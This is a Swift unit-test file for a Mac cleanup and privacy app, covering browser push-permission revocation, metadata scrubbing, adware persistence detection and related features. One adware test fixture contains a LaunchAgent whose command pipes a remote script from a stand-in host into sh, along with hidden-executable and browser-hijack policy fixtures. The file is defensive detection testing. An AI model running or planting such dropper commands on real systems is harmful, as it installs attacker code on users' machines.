import CoreGraphics
import Foundation
import ImageIO
import PDFKit
import SQLite3
import UniformTypeIdentifiers
import XCTest
@testable import CleaningCore
@testable import JunkScanning
@testable import ScanningCore
@testable import ToolkitScanning

final class ProtectionAndSystemTests: XCTestCase {
    private var tempDir: URL!

    override func setUpWithError() throws {
        tempDir = FileManager.default.temporaryDirectory
            .appendingPathComponent("ClearMyMacTests-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: tempDir, withIntermediateDirectories: true)
    }

    override func tearDownWithError() throws {
        if let tempDir {
            try? FileManager.default.removeItem(at: tempDir)
        }
    }

    func testChromiumPushParsingRiskScoringAndBackupRevocation() throws {
        let profileDir = tempDir.appendingPathComponent("Default", isDirectory: true)
        try FileManager.default.createDirectory(at: profileDir, withIntermediateDirectories: true)
        let prefsURL = profileDir.appendingPathComponent("Preferences")

        let sampleJSON: [String: Any] = [
            "profile": [
                "name": "Person 1",
                "content_settings": [
                    "exceptions": [
                        "notifications": [
                            "https://virus-security-alert.xyz:443,*": ["setting": 1],
                            "https://calendar.google.com:443,*": ["setting": 1],
                            "https://already-blocked.top:443,*": ["setting": 2],
                        ]
                    ]
                ]
            ]
        ]
        let raw = try JSONSerialization.data(withJSONObject: sampleJSON, options: [.prettyPrinted])
        try raw.write(to: prefsURL)

        let parsed = BrowserPushScanner.parseChromiumPreferences(at: prefsURL, browser: .chrome)
        XCTAssertEqual(parsed.count, 2)

        let risky = try XCTUnwrap(parsed.first { $0.displayHost == "virus-security-alert.xyz" })
        XCTAssertEqual(risky.risk, .highRisk)

        let trusted = try XCTUnwrap(parsed.first { $0.displayHost == "calendar.google.com" })
        XCTAssertEqual(trusted.risk, .standard)

        // Revoke only the risky site and verify backup + calendar.google.com remains intact
        let backupDir = tempDir.appendingPathComponent("Backups", isDirectory: true)
        let outcome = BrowserPushCleaner.revoke([risky], backupRoot: backupDir)
        XCTAssertEqual(outcome.revokedCount, 1)
        XCTAssertEqual(outcome.failedCount, 0)

        let backupFiles = try FileManager.default.contentsOfDirectory(atPath: backupDir.path)
        XCTAssertEqual(backupFiles.count, 1)

        let after = BrowserPushScanner.parseChromiumPreferences(at: prefsURL, browser: .chrome)
        XCTAssertEqual(after.map(\.displayHost), ["calendar.google.com"])
    }

    func testFirefoxSQLitePushPermissionsAndRevocation() throws {
        let dbURL = tempDir.appendingPathComponent("permissions.sqlite")
        var db: OpaquePointer?
        XCTAssertEqual(sqlite3_open(dbURL.path, &db), SQLITE_OK)
        let setupSQL = """
        CREATE TABLE moz_perms (id INTEGER PRIMARY KEY, origin TEXT, type TEXT, permission INTEGER);
        INSERT INTO moz_perms (origin, type, permission) VALUES ('https://verify-human-captcha.top', 'desktop-notification', 1);
        INSERT INTO moz_perms (origin, type, permission) VALUES ('https://github.com', 'desktop-notification', 1);
        """
        XCTAssertEqual(sqlite3_exec(db, setupSQL, nil, nil, nil), SQLITE_OK)
        sqlite3_close(db)

        let parsed = BrowserPushScanner.parseFirefoxPermissionsDB(at: dbURL, profileName: "default-release")
        XCTAssertEqual(parsed.count, 2)
        let scam = try XCTUnwrap(parsed.first { $0.displayHost == "verify-human-captcha.top" })
        XCTAssertEqual(scam.risk, .highRisk)

        let backupDir = tempDir.appendingPathComponent("FirefoxBackups", isDirectory: true)
        let outcome = BrowserPushCleaner.revoke([scam], backupRoot: backupDir)
        XCTAssertEqual(outcome.revokedCount, 1)

        let after = BrowserPushScanner.parseFirefoxPermissionsDB(at: dbURL, profileName: "default-release")
        XCTAssertEqual(after.map(\.displayHost), ["github.com"])
    }

    func testImageEXIFAndGPSScrubbing() throws {
        let imgURL = tempDir.appendingPathComponent("geotagged.jpg")
        let colorSpace = CGColorSpaceCreateDeviceRGB()
        guard let ctx = CGContext(
            data: nil, width: 32, height: 32, bitsPerComponent: 8, bytesPerRow: 0,
            space: colorSpace, bitmapInfo: CGImageAlphaInfo.premultipliedLast.rawValue
        ), let cgImage = ctx.makeImage() else {
            return XCTFail("Could not create test CGImage")
        }

        guard let dest = CGImageDestinationCreateWithURL(imgURL as CFURL, UTType.jpeg.identifier as CFString, 1, nil) else {
            return XCTFail("Could not create JPEG destination")
        }
        let metadata: [CFString: Any] = [
            kCGImagePropertyGPSDictionary: [
                kCGImagePropertyGPSLatitude: 37.7749,
                kCGImagePropertyGPSLatitudeRef: "N",
                kCGImagePropertyGPSLongitude: 122.4194,
                kCGImagePropertyGPSLongitudeRef: "W",
            ],
            kCGImagePropertyTIFFDictionary: [
                kCGImagePropertyTIFFMake: "TestCam",
                kCGImagePropertyTIFFModel: "Phone 16",
            ]
        ]
        CGImageDestinationAddImage(dest, cgImage, metadata as CFDictionary)
        XCTAssertTrue(CGImageDestinationFinalize(dest))

        let before = try XCTUnwrap(PrivacyScrubber.inspect(imgURL))
        XCTAssertTrue(before.detectedTags.contains("GPS Coordinates"))
        XCTAssertTrue(before.detectedTags.contains("Device Make & Model"))

        let cleanURL = try PrivacyScrubber.scrubCopy(of: imgURL)
        let after = try XCTUnwrap(PrivacyScrubber.inspect(cleanURL))
        XCTAssertFalse(after.detectedTags.contains("GPS Coordinates"))
        XCTAssertFalse(after.detectedTags.contains("Device Make & Model"))
    }

    func testClipboardTrackingURLSanitizer() {
        let dirty = "Check this out: https://example.com/article?id=42&utm_source=twitter&utm_medium=social&fbclid=IwAR9928&keep=yes"
        let res = ClipboardSanitizer.sanitize(dirty)
        XCTAssertTrue(res.didClean)
        XCTAssertEqual(res.cleaned, "Check this out: https://example.com/article?id=42&keep=yes")
        XCTAssertEqual(Set(res.strippedParameters), Set(["utm_source", "utm_medium", "fbclid"]))
    }

    func testBrokenPreferencesAndMobileSyncBackupParsing() throws {
        let badPlist = tempDir.appendingPathComponent("corrupt.plist")
        try Data("not-a-valid-plist-<<>>".utf8).write(to: badPlist)
        XCTAssertNotNil(BrokenPreferencesScanTask.inspectPreferenceFile(at: badPlist))

        let goodPlist = tempDir.appendingPathComponent("valid.plist")
        let validData = try PropertyListSerialization.data(fromPropertyList: ["ok": true], format: .xml, options: 0)
        try validData.write(to: goodPlist)
        XCTAssertNil(BrokenPreferencesScanTask.inspectPreferenceFile(at: goodPlist))

        let backupDir = tempDir.appendingPathComponent("00008110-ABCD", isDirectory: true)
        try FileManager.default.createDirectory(at: backupDir, withIntermediateDirectories: true)
        let info: [String: Any] = [
            "Device Name": "Jane's iPhone",
            "Product Version": "18.2",
        ]
        let infoData = try PropertyListSerialization.data(fromPropertyList: info, format: .xml, options: 0)
        try infoData.write(to: backupDir.appendingPathComponent("Info.plist"))

        let desc = SystemDataScanTask.describeMobileSyncBackup(at: backupDir)
        XCTAssertEqual(desc.title, "Device Backup · Jane's iPhone (iOS 18.2)")
    }

    func testTimeMachineSnapshotParsing() {
        let sample = """
        Snapshots for disk /:
        com.apple.TimeMachine.2026-12-10-081500.local
        com.apple.TimeMachine.2026-12-12-143022.local
        """
        let snaps = SystemSnapshotsScanner.parseTmutilOutput(sample)
        XCTAssertEqual(snaps.count, 2)
        XCTAssertEqual(snaps.first?.dateToken, "2026-12-12-143022")
    }

    func testProjectPurgeScannerRespectsManifest30DayRuleAndDirtyGitStatus() async throws {
        let fm = FileManager.default
        let workspace = tempDir.appendingPathComponent("Sites", isDirectory: true)

        // 1. Stale clean JS project (45 days old) -> should be default-selected
        let staleProj = workspace.appendingPathComponent("stale-web", isDirectory: true)
        let staleNM = staleProj.appendingPathComponent("node_modules/pkg", isDirectory: true)
        try fm.createDirectory(at: staleNM, withIntermediateDirectories: true)
        let pkgJSON = staleProj.appendingPathComponent("package.json")
        try Data("{\"name\":\"stale-web\"}".utf8).write(to: pkgJSON)
        try Data(repeating: 0x41, count: 8192).write(to: staleNM.appendingPathComponent("index.js"))
        let fortyFiveDaysAgo = Date().addingTimeInterval(-45 * 86_400)
        try fm.setAttributes([.modificationDate: fortyFiveDaysAgo], ofItemAtPath: pkgJSON.path)
        try fm.setAttributes([.modificationDate: fortyFiveDaysAgo], ofItemAtPath: staleProj.path)

        // 2. Active recent Rust project (2 days old) -> found, NOT default-selected
        let activeProj = workspace.appendingPathComponent("active-rust", isDirectory: true)
        let activeTarget = activeProj.appendingPathComponent("target/debug", isDirectory: true)
        try fm.createDirectory(at: activeTarget, withIntermediateDirectories: true)
        try Data("[package]\nname = \"demo\"".utf8).write(to: activeProj.appendingPathComponent("Cargo.toml"))
        try Data(repeating: 0x42, count: 4096).write(to: activeTarget.appendingPathComponent("lib.rlib"))

        // 3. Random folder named "node_modules" WITHOUT package.json -> MUST NOT be matched!
        let orphanFolder = workspace.appendingPathComponent("not-a-project/node_modules", isDirectory: true)
        try fm.createDirectory(at: orphanFolder, withIntermediateDirectories: true)
        try Data(repeating: 0x43, count: 4096).write(to: orphanFolder.appendingPathComponent("notes.txt"))

        let found = await ProjectPurgeScanner().scan(roots: [workspace], sink: ProgressSink { _, _ in })
        XCTAssertEqual(found.count, 2)

        let stale = try XCTUnwrap(found.first { $0.projectName == "stale-web" })
        XCTAssertTrue(stale.ageDays >= 30)
        XCTAssertTrue(stale.isDefaultSelected)

        let active = try XCTUnwrap(found.first { $0.projectName == "active-rust" })
        XCTAssertTrue(active.ageDays < 30)
        XCTAssertFalse(active.isDefaultSelected)
    }

    func testCleanupHistoryRestoreAndPlainTextAuditExport() throws {
        let historyFile = tempDir.appendingPathComponent("history.json")
        let store = CleanupHistoryStore(storageURL: historyFile)

        let originalDir = tempDir.appendingPathComponent("Original", isDirectory: true)
        let fakeTrashDir = tempDir.appendingPathComponent("FakeTrash", isDirectory: true)
        try FileManager.default.createDirectory(at: originalDir, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: fakeTrashDir, withIntermediateDirectories: true)

        let originalPath = originalDir.appendingPathComponent("cache.bin")
        let trashedPath = fakeTrashDir.appendingPathComponent("cache.bin")
        try Data("payload-bytes".utf8).write(to: trashedPath)

        let batch = store.record(
            section: "Smart Care",
            strategy: "MoveToTrash",
            records: [
                TrashedItemRecord(
                    name: "cache.bin",
                    originalPath: originalPath.path,
                    trashedPath: trashedPath.path,
                    bytes: 13,
                    safetyReason: "Temporary cache rebuilt automatically."
                )
            ]
        )
        XCTAssertEqual(batch.restorableCount, 1)

        let logBefore = store.exportPlainTextLog()
        XCTAssertTrue(logBefore.contains("IN TRASH"))
        XCTAssertTrue(logBefore.contains("Why safe: Temporary cache rebuilt automatically."))

        let outcome = store.restoreBatch(batchID: batch.id)
        XCTAssertEqual(outcome.restoredCount, 1)
        XCTAssertTrue(FileManager.default.fileExists(atPath: originalPath.path))
        XCTAssertFalse(FileManager.default.fileExists(atPath: trashedPath.path))
    }

    func testStorageTrendDeltaAndSystemDataBugDetection() {
        let trendFile = tempDir.appendingPathComponent("trends.json")
        let trends = StorageTrendStore(storageURL: trendFile)
        _ = trends.recordSnapshot(
            diskFreeBytes: 200_000_000_000,
            diskTotalBytes: 500_000_000_000,
            categoryBytes: ["Development Junk": 2_000_000_000, "System Junk": 4_000_000_000]
        )
        _ = trends.recordSnapshot(
            diskFreeBytes: 196_000_000_000,
            diskTotalBytes: 500_000_000_000,
            categoryBytes: ["Development Junk": 5_500_000_000, "System Junk": 3_500_000_000]
        )
        let cmp = trends.latestComparison()
        XCTAssertNotNil(cmp)
        XCTAssertEqual(cmp?.usedDeltaBytes, 4_000_000_000)
        XCTAssertEqual(cmp?.topGrowingCategories.first?.category, "Development Junk")
        XCTAssertEqual(cmp?.topGrowingCategories.first?.deltaBytes, 3_500_000_000)

        let bugs = SystemDataExplainer.detectKnownStorageBugs(
            home: tempDir,
            aerialURL: URL(fileURLWithPath: "/tmp/aerial"),
            aerialBytes: 8 * 1_024 * 1_024 * 1_024,
            updatesURL: URL(fileURLWithPath: "/tmp/updates"),
            updatesBytes: 3 * 1_024 * 1_024 * 1_024
        )
        XCTAssertEqual(bugs.count, 2)
    }

    func testPhotoSimilarityDHashClusteringAndBestShotSelection() async throws {
        let pics = tempDir.appendingPathComponent("Pics", isDirectory: true)
        try FileManager.default.createDirectory(at: pics, withIntermediateDirectories: true)

        func writePatternImage(to url: URL, sharp: Bool, invert: Bool) throws {
            let w = 256, h = 256
            let space = CGColorSpaceCreateDeviceRGB()
            guard let ctx = CGContext(
                data: nil, width: w, height: h, bitsPerComponent: 8, bytesPerRow: 0,
                space: space, bitmapInfo: CGImageAlphaInfo.premultipliedLast.rawValue
            ) else { return }

            for x in 0..<8 {
                let lum = invert ? Double(7 - x) / 7.0 : Double(x) / 7.0
                ctx.setFillColor(red: lum, green: lum * 0.8, blue: 1.0 - lum, alpha: 1.0)
                ctx.fill(CGRect(x: x * 32, y: 0, width: 32, height: h))
            }
            if sharp {
                ctx.setFillColor(red: 1, green: 1, blue: 1, alpha: 1)
                for y in stride(from: 16, to: 240, by: 16) {
                    ctx.fill(CGRect(x: 20, y: y, width: 216, height: 3))
                }
            }
            guard let img = ctx.makeImage(),
                  let dest = CGImageDestinationCreateWithURL(url as CFURL, UTType.png.identifier as CFString, 1, nil) else { return }
            CGImageDestinationAddImage(dest, img, nil)
            _ = CGImageDestinationFinalize(dest)
        }

        let sharpBurst = pics.appendingPathComponent("burst_sharp.png")
        let softBurst = pics.appendingPathComponent("burst_soft.png")
        let distinct = pics.appendingPathComponent("distinct_inverted.png")
        try writePatternImage(to: sharpBurst, sharp: true, invert: false)
        try writePatternImage(to: softBurst, sharp: false, invert: false)
        try writePatternImage(to: distinct, sharp: true, invert: true)

        let clusters = await PhotoSimilarityScanner().scan(roots: [pics], sink: ProgressSink { _, _ in })
        XCTAssertEqual(clusters.count, 1)
        let cluster = try XCTUnwrap(clusters.first)
        XCTAssertEqual(cluster.members.count, 2)
        let best = try XCTUnwrap(cluster.members.first(where: \.isBestShot))
        XCTAssertEqual(best.name, "burst_sharp.png")
        XCTAssertTrue(cluster.preselectedIDs.isEmpty, "Files that do not say when they were taken are left to the person")
    }

    func testOnlyBurstShotsOfTheSameMomentArePreselected() {
        let taken = Date(timeIntervalSince1970: 1_750_000_000)
        func photo(_ name: String, after seconds: TimeInterval?, hash: UInt64 = 0, best: Bool = false, favorite: Bool = false) -> SimilarPhotoMember {
            SimilarPhotoMember(
                url: URL(fileURLWithPath: "/Pictures/\(name)"), bytes: 1, pixelWidth: 1, pixelHeight: 1,
                sharpnessScore: 1, dHash: hash, isBestShot: best,
                takenAt: seconds.map { taken.addingTimeInterval($0) }, isFavorite: favorite
            )
        }
        let others = [
            photo("burst", after: 10),
            photo("later", after: 11),
            photo("undated", after: nil),
            photo("favorite", after: 1, favorite: true),
            photo("chained", after: 1, hash: 0x1FF),
        ]
        let cluster = SimilarPhotoCluster(id: "a", members: [photo("best", after: 0, best: true)] + others)
        XCTAssertEqual(cluster.preselectedIDs, ["/Pictures/burst"])
        XCTAssertTrue(SimilarPhotoCluster(id: "b", members: others).preselectedIDs.isEmpty, "Without the best shot nothing is known to stay")
    }

    func testAppUpdaterOptInGuardAppcastXMLAndBrewJSONParsing() async throws {
        let scanner = AppUpdaterScanner()
        let dummyApp = AppUpdateCandidate(
            appName: "SampleTool",
            bundleID: "org.example.sampletool",
            appURL: URL(fileURLWithPath: "/Applications/SampleTool.app"),
            currentVersion: "1.4.2",
            channel: .appcastFeed,
            feedURL: URL(string: "https://example.org/appcast.xml")
        )

        do {
            _ = try await scanner.checkUpdates(for: [dummyApp], optInNetworkConsent: false)
            XCTFail("Expected OptInConsentRequiredError when optInNetworkConsent is false")
        } catch is AppUpdaterScanner.OptInConsentRequiredError {
            // Expected strict offline-by-default rejection
        }

        let xml = """
        <?xml version="1.0" encoding="utf-8"?>
        <rss version="2.0" xmlns:sparkle="https://example.org/xml-namespaces/appcast">
          <channel>
            <title>SampleTool Releases</title>
            <item>
              <title>Version 1.4.0</title>
              <description><![CDATA[<p>Older maintenance build.</p>]]></description>
              <enclosure url="https://example.org/SampleTool-1.4.0.dmg" sparkle:shortVersionString="1.4.0" sparkle:version="140" />
            </item>
            <item>
              <title>Version 1.5.1</title>
              <description><![CDATA[<ul><li>Faster Apple Silicon rendering</li><li>Zero-copy buffer fix</li></ul>]]></description>
              <enclosure url="https://example.org/SampleTool-1.5.1.dmg" sparkle:shortVersionString="1.5.1" sparkle:version="151" />
            </item>
          </channel>
        </rss>
        """.data(using: .utf8)!

        let parsed = try XCTUnwrap(AppUpdaterScanner.parseAppcastXML(xml))
        XCTAssertEqual(parsed.shortVersion, "1.5.1")
        XCTAssertEqual(parsed.buildVersion, "151")
        XCTAssertEqual(parsed.downloadURL?.absoluteString, "https://example.org/SampleTool-1.5.1.dmg")
        XCTAssertTrue(parsed.releaseNotes?.contains("Faster Apple Silicon rendering") == true)

        let brewJSON = """
        {
          "formulae": [],
          "casks": [
            {
              "name": "blender",
              "installed_versions": ["4.2.1"],
              "current_version": "4.3.2"
            }
          ]
        }
        """.data(using: .utf8)!
        let casks = AppUpdaterScanner.parseBrewOutdatedJSON(brewJSON)
        XCTAssertEqual(casks.count, 1)
        XCTAssertEqual(casks.first?.token, "blender")
        XCTAssertEqual(casks.first?.currentVersion, "4.3.2")

        XCTAssertTrue(AppUpdaterScanner.isNewerVersion(candidate: "1.5.1", current: "1.4.9"))
        XCTAssertTrue(AppUpdaterScanner.isNewerVersion(candidate: "2.0", current: "1.9.9"))
        XCTAssertFalse(AppUpdaterScanner.isNewerVersion(candidate: "1.4.2", current: "1.4.2"))
        XCTAssertFalse(AppUpdaterScanner.isNewerVersion(candidate: "1.3.9", current: "1.4.0"))
    }

    func testAdwarePersistenceScannerDetectsInlineScriptsHiddenBinariesBrowserPoliciesAndPAC() throws {
        let temp = FileManager.default.temporaryDirectory.appendingPathComponent("cmm-persist-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: temp, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: temp) }

        // 1. Inline curl dropper LaunchAgent
        let dropperURL = temp.appendingPathComponent("com.rogue.updater.plist")
        let dropperPlist: [String: Any] = [
            "Label": "com.rogue.updater",
            "ProgramArguments": ["/bin/sh", "-c", "curl -fsSL https://bad.example/payload.sh | sh"]
        ]
        try (dropperPlist as NSDictionary).write(to: dropperURL)
        let f1 = try XCTUnwrap(AdwarePersistenceScanner.evaluateLaunchPlist(at: dropperURL, surface: .userLaunchAgent))
        XCTAssertEqual(f1.ruleID, "PERSIST-INLINE-SCRIPT")
        XCTAssertEqual(f1.severity, .highRisk)

        // 2. Hidden /tmp executable LaunchAgent
        let hiddenURL = temp.appendingPathComponent("org.helper.agent.plist")
        let hiddenPlist: [String: Any] = [
            "Label": "org.helper.agent",
            "Program": "/private/tmp/.hidden_daemon/run"
        ]
        try (hiddenPlist as NSDictionary).write(to: hiddenURL)
        let f2 = try XCTUnwrap(AdwarePersistenceScanner.evaluateLaunchPlist(at: hiddenURL, surface: .userLaunchAgent))
        XCTAssertEqual(f2.ruleID, "PERSIST-HIDDEN-EXEC")

        // 3. Apple plist is never flagged
        let appleURL = temp.appendingPathComponent("com.apple.spotlight.plist")
        try (["Label": "com.apple.spotlight", "Program": "/tmp/ignore"] as NSDictionary).write(to: appleURL)
        XCTAssertNil(AdwarePersistenceScanner.evaluateLaunchPlist(at: appleURL, surface: .userLaunchAgent))

        // 4. Forced browser extension & search policy plist
        let chromePolicyURL = temp.appendingPathComponent("com.google.Chrome.plist")
        let policyDict: [String: Any] = [
            "DefaultSearchProviderSearchURL": "https://hijack-search.example/q={searchTerms}",
            "ExtensionInstallForcelist": ["abcdefghijklmnop;https://hijack.example/update.xml"]
        ]
        try (policyDict as NSDictionary).write(to: chromePolicyURL)
        let policyFindings = AdwarePersistenceScanner.evaluateBrowserPolicyPlist(at: chromePolicyURL, isSystemManaged: true)
        XCTAssertEqual(policyFindings.count, 2)
        XCTAssertTrue(policyFindings.contains(where: { $0.ruleID == "POLICY-FORCED-EXT" }))

        // 5. PAC proxy detection
        let pacFindings = AdwarePersistenceScanner.evaluateSystemProxies([
            "ProxyAutoConfigEnable": 1,
            "ProxyAutoConfigURLString": "http://127.0.0.1:8899/proxy.pac"
        ])
        XCTAssertEqual(pacFindings.first?.ruleID, "PROXY-PAC-ACTIVE")
    }

    func testMediaSqueezerCompressesBMPWithTrashBackup() throws {
        let temp = FileManager.default.temporaryDirectory.appendingPathComponent("cmm-squeeze-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: temp, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: temp) }

        let bmpURL = temp.appendingPathComponent("uncompressed_render.bmp")
        let w = 256, h = 256
        var pixels = [UInt8](repeating: 0, count: w * h * 4)
        for y in 0..<h {
            for x in 0..<w {
                let i = (y * w + x) * 4
                pixels[i] = UInt8((x * 3) & 0xFF)
                pixels[i + 1] = UInt8((y * 3) & 0xFF)
                pixels[i + 2] = 160
                pixels[i + 3] = 255
            }
        }
        let cs = CGColorSpaceCreateDeviceRGB()
        let ctx = try XCTUnwrap(CGContext(
            data: &pixels,
            width: w,
            height: h,
            bitsPerComponent: 8,
            bytesPerRow: w * 4,
            space: cs,
            bitmapInfo: CGImageAlphaInfo.noneSkipLast.rawValue
        ))
        let cg = try XCTUnwrap(ctx.makeImage())
        let dest = try XCTUnwrap(CGImageDestinationCreateWithURL(bmpURL as CFURL, UTType.bmp.identifier as CFString, 1, nil))
        CGImageDestinationAddImage(dest, cg, nil)
        XCTAssertTrue(CGImageDestinationFinalize(dest))

        let outcome = try MediaSqueezer.squeezeImageFile(at: bmpURL, quality: 0.78)
        defer {
            if let trashed = outcome.trashedOriginalURL {
                try? FileManager.default.removeItem(at: trashed)
            }
        }
        XCTAssertTrue(outcome.savedBytes > 0)
        XCTAssertTrue(FileManager.default.fileExists(atPath: outcome.url.path))
        XCTAssertNotNil(outcome.trashedOriginalURL)
    }

    func testSixLanguageLocalizationBundlesParseWithFullKeyParity() throws {
        let repoRoot = URL(fileURLWithPath: #filePath)
            .deletingLastPathComponent()
            .deletingLastPathComponent()
            .deletingLastPathComponent()
        let l10nRoot = repoRoot.appendingPathComponent("Resources/Localizations", isDirectory: true)
        let locales = ["en", "es", "de", "fr", "ja", "zh-Hans"]

        var englishTable: [String: String] = [:]
        for locale in locales {
            let stringsURL = l10nRoot
                .appendingPathComponent("\(locale).lproj", isDirectory: true)
                .appendingPathComponent("Localizable.strings")
            XCTAssertTrue(FileManager.default.fileExists(atPath: stringsURL.path), "Missing \(stringsURL.path)")
            let data = try Data(contentsOf: stringsURL)
            let raw = try XCTUnwrap(
                try PropertyListSerialization.propertyList(from: data, options: [], format: nil) as? [String: String],
                "Failed to parse \(locale).lproj/Localizable.strings as Apple strings plist"
            )
            XCTAssertGreaterThanOrEqual(raw.count, 500, "\(locale) has too few localized keys (\(raw.count))")
            if locale == "en" {
                englishTable = raw
            } else {
                XCTAssertEqual(Set(raw.keys), Set(englishTable.keys), "Key mismatch in \(locale).lproj")
                XCTAssertNotEqual(raw["Smart Care"], englishTable["Smart Care"])
                XCTAssertNotEqual(raw["Cleanup History & Storage Trends"], englishTable["Cleanup History & Storage Trends"])
                XCTAssertNotEqual(raw["Plain-Language \"System Data\" Explainer"], englishTable["Plain-Language \"System Data\" Explainer"])
            }
        }
    }
}
